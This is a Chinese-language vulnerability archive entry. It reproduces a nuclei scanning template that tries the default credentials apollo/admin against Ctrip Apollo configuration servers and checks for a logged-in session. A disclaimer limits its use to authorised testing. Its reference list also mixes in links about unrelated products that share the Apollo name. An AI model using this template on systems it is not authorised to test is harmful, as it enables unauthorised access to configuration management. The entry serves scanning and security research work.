---
title: 'apollo-default-login: Apollo Default Login'
cve: ''
severity: 高危
type: ''
vendor: ctrip
product: Apollo Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apollo/apollo-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ivkTZPMJzOPg6E9HF44DeGv_oGDba-fEpKVhxEt6rYUs4NYhcxpx2TbSknVNNTPhyjWdjPWyvnk
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apollo/apollo-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_apollo_default_login/
- https://s4e.io/tools/apollo-default-login-scanner
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/apollo-panel.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://www.youtube.com/watch?v=oTYzH9yWKn0
- https://github.com/ClassicOldSong/Apollo
- https://github.com/apolloconfig/apollo/wiki
- https://www.reddit.com/r/MoonlightStreaming/comments/1iq55k7/apollo_now_requiring_signin/
- https://knowledge.apollo.io/hc/en-us/articles/4409297260173-Reset-Your-Apollo-Password
---

# apollo-default-login: Apollo Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ivkTZPMJzOPg6E9HF44DeGv_oGDba-fEpKVhxEt6rYUs4NYhcxpx2TbSknVNNTPhyjWdjPWyvnk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apollo Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Apollo default login was discovered.

## PoC

```yaml
id: apollo-default-login

info:
  name: Apollo Default Login
  author: PaperPen
  severity: high
  description: An Apollo default login was discovered.
  reference:
    - https://github.com/apolloconfig/apollo
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:ctrip:apollo:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.favicon.hash:11794165
    product: apollo
    vendor: ctrip
  tags: apollo,default-login,vuln

http:
  - raw:
      - |
        POST /signin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/signin?

        username={{user}}&password={{pass}}&login-submit=Login
      - |
        GET /user HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      user:
        - apollo
      pass:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '"userId":'
          - '"email":'
        condition: or

      - type: dsl
        dsl:
          - "status_code_1 == 302 && status_code_2 == 200"
          - "contains(tolower(header_2), 'application/json')"
        condition: and
# digest: 4a0a00473045022100ca1858d05e7c6d9bbb65b3386d7fa3cfdbff532776299d17064660b9468494cf0220509409898b733bb4c3db8b598cb2ef09fb48e657027bc64f1cf6fde8abead413:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apollo-default-login-apollo-default-login.yaml`](../../pocs/2025/2025_apollo-default-login-apollo-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apollo/apollo-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apollo/apollo-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_apollo_default_login/
- https://s4e.io/tools/apollo-default-login-scanner
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/apollo-panel.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://www.youtube.com/watch?v=oTYzH9yWKn0
- https://github.com/ClassicOldSong/Apollo
- https://github.com/apolloconfig/apollo/wiki
- https://www.reddit.com/r/MoonlightStreaming/comments/1iq55k7/apollo_now_requiring_signin/
- https://knowledge.apollo.io/hc/en-us/articles/4409297260173-Reset-Your-Apollo-Password
